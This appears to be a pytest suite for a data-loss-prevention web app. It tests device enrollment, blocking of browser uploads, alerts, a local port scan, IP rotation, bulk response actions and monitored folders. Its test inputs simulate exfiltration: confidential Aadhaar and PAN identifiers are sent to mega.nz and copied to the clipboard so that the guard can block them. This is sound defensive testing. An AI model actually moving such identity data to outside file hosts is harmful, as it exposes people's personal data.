    assert res["e2e_event_p95_ms"] < 5000.0
    assert res["offline_flush_count"] == 25
    assert res["offline_flush_dropped"] == 0
    assert res["synthetic_accuracy"]["precision"] >= 0.85
    assert res["synthetic_accuracy"]["recall"] >= 0.85


def test_browser_upload_guard_auto_connects_all_devices_and_attributes_alerts(
    tmp_path: Path, monkeypatch
) -> None:
    """Verify connecting Desktop or Mobile automatically activates Browser Upload Guard & attributes blocked upload alerts."""
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "brw_admin", "password": "StrongPassword123!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "brw_admin", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Connect Desktop + Phone -> both auto-register in Browser Upload DLP Guard status
        assert client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "DESKTOP-WIN-01",
                "device_name": "DESKTOP-WIN-01",
                "owner_username": "brw_admin",
                "os_platform": "Windows 11",
                "device_category": "Laptop/PC",
            },
        ).status_code == 200
        assert client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "PHONE-VIVO-V17",
                "device_name": "Vivo V17",
                "owner_username": "brw_admin",
                "os_platform": "Android 12 (Phone)",
                "device_model": "vivo 1919",
                "device_category": "Phone",
                "browser_agent": "Chrome 132",
            },
        ).status_code == 200

        st = client.get("/api/v1/browser/status", headers=hdr)
        assert st.status_code == 200
        sdata = st.json()
        assert sdata["status"] == "online"
        assert sdata["online_count"] >= 2
        by_id = {ext["extension_id"]: ext for ext in sdata["extensions"]}
        assert by_id["DESKTOP-WIN-01"]["is_mobile"] is False
        assert by_id["PHONE-VIVO-V17"]["is_mobile"] is True
        assert by_id["PHONE-VIVO-V17"]["device_name"] == "Vivo V17"

        # 2. Trigger browser upload block on PHONE-VIVO-V17 -> creates alert attributed to PHONE-VIVO-V17 & updates counters
        chk = client.post(
            "/api/v1/browser/upload-check",
            headers=hdr,
            json={
                "device_id": "PHONE-VIVO-V17",
                "destination_url": "https://mega.nz/upload",
                "file_name": "Customer_Aadhaar.txt",
                "content_text": "CONFIDENTIAL Customer Aadhaar 799273987131 PAN ABCDE1234F",
            },
        )
        assert chk.status_code == 200
        cdata = chk.json()
        assert cdata["allowed"] is False and cdata["action"] == "BLOCK"
        assert cdata["alert_id"] is not None

        alerts = client.get("/api/v1/alerts", headers=hdr).json()
        assert any(a["device_id"] == "PHONE-VIVO-V17" and a["id"] == cdata["alert_id"] for a in alerts)

        st2 = client.get("/api/v1/browser/status", headers=hdr).json()
        by_id2 = {ext["extension_id"]: ext for ext in st2["extensions"]}
        assert by_id2["PHONE-VIVO-V17"]["scanned_uploads"] == 1
        assert by_id2["PHONE-VIVO-V17"]["blocked_uploads"] == 1
        assert by_id2["PHONE-VIVO-V17"]["last_page_host"] == "mega.nz"

        # 3. Removing PHONE-VIVO-V17 also removes its browser upload guard registration cleanly
        assert client.delete("/api/v1/devices/PHONE-VIVO-V17", headers=hdr).status_code == 200
        st3 = client.get("/api/v1/browser/status", headers=hdr).json()
        assert all(ext["extension_id"] != "PHONE-VIVO-V17" for ext in st3["extensions"])






















































def _bootstrap_admin_headers(client: TestClient, username: str = "admin_net") -> dict[str, str]:
    client.post("/api/v1/auth/register", json={"username": username, "password": "Password1!"})
    tok = client.post("/api/v1/auth/login", json={"username": username, "password": "Password1!"}).json()["access_token"]
    return {"Authorization": f"Bearer {tok}"}


def test_network_defense_mtd_and_port_scan(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        hdr = _bootstrap_admin_headers(client)
        posture = client.get("/api/v1/kernel-os/network-defense", headers=hdr)
        assert posture.status_code == 200, posture.text
        pdata = posture.json()
        assert "stability" in pdata and "mtd_state" in pdata and "available_ips" in pdata
        assert 0 <= pdata["stability"]["stability_score"] <= 100

        scan = client.post(
            "/api/v1/kernel-os/network-scan",
            headers=hdr,
            json={"target_host": "127.0.0.1", "revoke_on_attack": True},
        )
        assert scan.status_code == 200, scan.text
        sdata = scan.json()
        assert "open_ports" in sdata and "stability" in sdata

        rot1 = client.post(
            "/api/v1/kernel-os/mtd-rotate",
            headers=hdr,
            json={"reason": "Pytest attack simulation rotation"},
        )
        assert rot1.status_code == 200, rot1.text
        r1 = rot1.json()
        assert r1["active_ip"] and r1["active_port"] >= 8000
        assert r1["rotation_count"] >= 1


def test_brand_inference_analytics_breakdown_and_bulk_soar(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    agent_hdr = {"X-API-Key": "test-agent-key-123456"}
    with TestClient(app) as client:
        hdr = _bootstrap_admin_headers(client, "admin_brand")
        enr = client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "PHONE-VIVO-STRICT",
                "device_name": "Vivo V17",
                "owner_username": "admin_brand",
                "os_platform": "Android 12",
                "device_brand": "Vivo",
                "device_model": "vivo 1919",
                "device_category": "Phone",
            },
        )
        assert enr.status_code == 200, enr.text
        assert enr.json()["device_brand"] == "Vivo"

        enr2 = client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "LINUX-NODE-01",
                "device_name": "Workstation Ubuntu",
                "owner_username": "admin_brand",
                "os_platform": "Ubuntu Linux 24.04",
                "device_brand": "Dell Inc.",
                "device_model": "XPS 15 9530",
                "device_category": "Laptop/PC",
            },
        )
        assert enr2.status_code == 200, enr2.text
        assert enr2.json()["device_brand"] == "Dell"

        ev = client.post(
            "/api/v1/events",
            headers=agent_hdr,
            json={
                "device_id": "PHONE-VIVO-STRICT",
                "username": "admin_brand",
                "event_type": "clipboard_pii_copy",
                "source_channel": "clipboard",
                "file_name": "aadhaar_list.txt",
                "content_text": "CONFIDENTIAL Aadhaar 799273987131 PAN ABCDE1234F",
                "occurred_at": datetime.now(timezone.utc).isoformat(),
            },
        )
        assert ev.status_code in (200, 201), ev.text
        alert_id = ev.json()["alert"]["id"]

        ana = client.get("/api/v1/analytics/dashboard", headers=hdr).json()
        assert "events_by_channel" in ana and ana["events_by_channel"].get("clipboard", 0) >= 1
        assert any(
            d["device_id"] == "PHONE-VIVO-STRICT"
            and d["device_brand"] == "Vivo"
            and d["event_count"] >= 1
            for d in ana["device_risk_breakdown"]
        )

        for act in ("contain_threat", "block_ip", "block_usb", "isolate_host"):
            bulk = client.post(
                "/api/v1/alerts/bulk-action",
                headers=hdr,
                json={"alert_ids": [alert_id], "action": act, "notes": f"Bulk SOAR {act} check"},
            )
            assert bulk.status_code == 200, bulk.text
            assert bulk.json()["processed_count"] == 1


def test_task_format_copilot_threat_feeds_bluetooth_and_light_ui(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        hdr = _bootstrap_admin_headers(client, "admin_cop")
        ask = client.post(
            "/api/v1/copilot/ask",
            headers=hdr,
            json={"question": "Scan network ports and rotate MTD IP", "execute_task": True},
        )
        assert ask.status_code == 200, ask.text
        adata = ask.json()
        assert isinstance(adata.get("tasks"), list) and len(adata["tasks"]) >= 1
        assert adata.get("executed") is True
        assert any(t.get("endpoint") and t.get("description") for t in adata["tasks"])

        intel = client.post("/api/v1/threat-intel/sync", headers=hdr)
        assert intel.status_code == 200, intel.text
        idata = intel.json()
        assert set((idata.get("threat_categories") or {}).keys()) >= {
            "data_breaches",
            "malware",
            "phishing",
            "active_threats",
        }

        html_resp = client.get("/")
        assert html_resp.status_code == 200
        body = html_resp.text
        assert "data-theme" in body and "light" in body
        assert "applyBulkAlertAction" in body and "runNetworkPortScan" in body
        assert "openDeviceInspector" in body and "runMtdRotate" in body

        from dlp_agent.bluetooth_relay import BluetoothFallbackRelay

        relay = BluetoothFallbackRelay(on_payload=lambda _: {"ok": True})
        started = relay.start()
        assert isinstance(started, bool)
        assert relay.status_reason
        relay.stop()


def test_host_drives_pnp_hardware_and_dynamic_monitored_folders(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        hdr = _bootstrap_admin_headers(client, "admin_drives")

        drives_resp = client.get("/api/v1/kernel-os/drives", headers=hdr)
        assert drives_resp.status_code == 200, drives_resp.text
        ddata = drives_resp.json()
        assert isinstance(ddata.get("partitions"), list)
        assert isinstance(ddata.get("usb_hardware"), list)
        assert isinstance(ddata.get("monitored_folders"), list) and len(ddata["monitored_folders"]) >= 1
        assert ddata.get("platform")

        bad_root = client.post(
            "/api/v1/kernel-os/drives/folders",
            headers=hdr,
            json={"folder_path": "C:\\"},
        )
        assert bad_root.status_code == 400

        custom_dir = tmp_path / "Drive_E_Finance"
        add_resp = client.post(
            "/api/v1/kernel-os/drives/folders",
            headers=hdr,
            json={"folder_path": str(custom_dir)},
        )
        assert add_resp.status_code == 200, add_resp.text
        added_paths = {f["path"]: f for f in add_resp.json()["monitored_folders"]}
        resolved_custom = str(custom_dir.resolve())
        assert resolved_custom in added_paths
        assert added_paths[resolved_custom]["is_custom"] is True

        pol_resp = client.get("/api/v1/settings/policy", headers=hdr)
        assert pol_resp.status_code == 200
        assert resolved_custom in pol_resp.json()["protected_dirs"]

        del_resp = client.delete(
            "/api/v1/kernel-os/drives/folders",
            headers=hdr,
            params={"folder_path": resolved_custom},
        )
        assert del_resp.status_code == 200, del_resp.text
        remaining_paths = [f["path"] for f in del_resp.json()["monitored_folders"]]
        assert resolved_custom not in remaining_paths

        pol_after = client.get("/api/v1/settings/policy", headers=hdr)
        assert resolved_custom not in pol_after.json()["protected_dirs"]

        html_resp = client.get("/")
        assert html_resp.status_code == 200
        assert "Host Drives, USB / MTP Hardware" in html_resp.text
        assert "addMonitoredDriveFolder" in html_resp.text
        assert "refreshHostDrives" in html_resp.text


def test_threat_scanner_amsi_checked_and_kernel_cache_speed(monkeypatch) -> None:
    from app import kernel_os, threat_scanner

    monkeypatch.setattr(
        threat_scanner,
        "scan_windows_amsi_buffer",
        lambda *_a, **_kw: {"checked": True, "provider": "Windows AMSI Test", "verdict": "clean", "result_code": 0},
    )
    scan_res = threat_scanner.scan_uploaded_file_bytes(
        file_name="sample_amsi.txt",
        data=b"hello benign document with no malware",
        check_live_intel=False,
    )
    assert scan_res["verdict"] in ("safe", "clean", "suspicious", "malicious")
    assert "Windows AMSI Test" in scan_res["intel_sources"]

    kernel_os.invalidate_kernel_caches()
    net1 = kernel_os.scan_network_ports_and_stability(use_cache=True)
    net2 = kernel_os.scan_network_ports_and_stability(use_cache=True)
    assert "stability" in net1 and net2["stability"]["stability_score"] >= 10


def test_dashboard_overview_and_analytics_navigation_safety(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        html_resp = client.get("/")
        assert html_resp.status_code == 200
        body = html_resp.text
        assert 'data-tab="analytics"' in body
        assert 'typeof chRaw === "object"' in body
        assert 'if (t === "dashboard") state.dashSub = "overview";' in body


def test_render_blueprint_and_postgres_ddl_compatibility(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    from app.database import SCHEMA_SQL, sqlite_ddl_to_postgres, translate_sqlite_sql_to_postgres

    render_txt = (Path(__file__).resolve().parents[1] / "render.yaml").read_text(encoding="utf-8")
    assert "astrasentinex-db" in render_txt
    assert "--proxy-headers" in render_txt
    assert "DLP_DATA_MASTER_KEY" in render_txt
    assert "DLP_PROTECTED_VAULT_DIR" in render_txt
    assert "DATABASE_URL" in render_txt

    pg_ddl = sqlite_ddl_to_postgres(SCHEMA_SQL)
    assert "AUTOINCREMENT" not in pg_ddl.upper()
    assert "app_runtime_settings" in pg_ddl

    pg_sql, ret_flag = translate_sqlite_sql_to_postgres(
        "INSERT INTO app_runtime_settings (setting_key, setting_value, updated_by, reason, updated_at) "
        "VALUES ('custom_protected_dirs_json', ?, ?, ?, ?) ON CONFLICT(setting_key) DO UPDATE SET setting_value = excluded.setting_value",
        has_params=True,
    )
    assert "%s" in pg_sql and not ret_flag

    # Verify proxy-forwarded HTTPS scheme propagates to invite commands behind Render proxy
    app = create_app()
    with TestClient(app) as client:
        hdr = _bootstrap_admin_headers(client, "admin_render")
        inv = client.post(
            "/api/v1/devices/invitations",
            headers=hdr,
            json={"label": "Cloud Test", "owner_username": "admin_render"},
        )
        assert inv.status_code == 201
        pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={
                "device_name": "Phone Cloud",
                "device_type": "Phone",
                "owner_username": "admin_render",
                "os_platform": "Android",
            },
        )
        assert pair.status_code == 200, pair.text
        assert "/pair/" in pair.json()["pair_url"]


def test_product_website_routes_and_assets_served(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        site_resp = client.get("/site/")
        assert site_resp.status_code == 200
        assert "AstraSentinex" in site_resp.text
        assert "SentinelDLP" in site_resp.text
        assert "evaluateSandboxPii" in site_resp.text

        redir_resp = client.get("/website")
        assert redir_resp.status_code == 200
        assert "AstraSentinex" in redir_resp.text

        css_resp = client.get("/site/styles.css")
        assert css_resp.status_code == 200
        js_resp = client.get("/site/app.js")
        assert js_resp.status_code == 200
        logo_resp = client.get("/site/assets/sentinel_logo.png")
        assert logo_resp.status_code == 200
        assert len(logo_resp.content) > 1000

        # Verify QR pair landing page on phones/tablets/laptops also exposes /site/
        hdr = _bootstrap_admin_headers(client, "admin_site_pair")
        pair_resp = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_name": "Tablet Site", "device_type": "Tablet", "owner_username": "admin_site_pair", "os_platform": "Android"},
        )
        assert pair_resp.status_code == 200
        pair_page = client.get(f"/pair/{pair_resp.json()['token']}")
        assert pair_page.status_code == 200
        assert "/site/" in pair_page.text
